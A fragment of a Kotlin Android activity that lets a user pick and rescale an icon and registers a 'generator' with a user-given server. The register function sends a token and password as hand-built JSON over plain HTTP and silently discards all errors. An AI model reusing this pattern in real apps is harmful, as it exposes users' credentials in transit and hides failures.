    private fun log(msg: String) = runOnUiThread { tvStatus.append("\n$msg") }

    override fun onActivityResult(req: Int, res: Int, data: Intent?) {
        super.onActivityResult(req, res, data)
        if (req == PICK_ICON && res == RESULT_OK) {
            data?.data?.let { uri ->
                try {
                    // Decode, scale to 192×192, store as PNG bytes
                    val raw = contentResolver.openInputStream(uri)?.readBytes() ?: return
                    val bmp = BitmapFactory.decodeByteArray(raw, 0, raw.size) ?: return
                    val scaled = Bitmap.createScaledBitmap(bmp, 192, 192, true)
                    val baos = ByteArrayOutputStream()
                    scaled.compress(Bitmap.CompressFormat.PNG, 100, baos)
                    iconBytes = baos.toByteArray()

                    ivIconPrev.setImageBitmap(scaled)
                    tvIconStatus.text = "[+] ${iconBytes!!.size / 1024} KB (192×192)"
                } catch (t: Throwable) {
                    tvIconStatus.text = "[!] icon fail: ${t.message}"
                }
            }
        }
    }

    private fun register(host: String, port: Int, genId: String, token: String, pwd: String) {
        try {
            val conn = URL("http://$host:$port/api/generator/register")
                .openConnection() as HttpURLConnection
            conn.requestMethod = "POST"; conn.doOutput = true
            conn.connectTimeout = 8_000; conn.readTimeout = 8_000
            conn.setRequestProperty("content-type", "application/json")
            conn.outputStream.use {
                it.write("""{"gen_id":"$genId","token":"$token","pwd":"$pwd"}""".toByteArray())
            }
            conn.responseCode
        } catch (_: Throwable) {}
    }
}
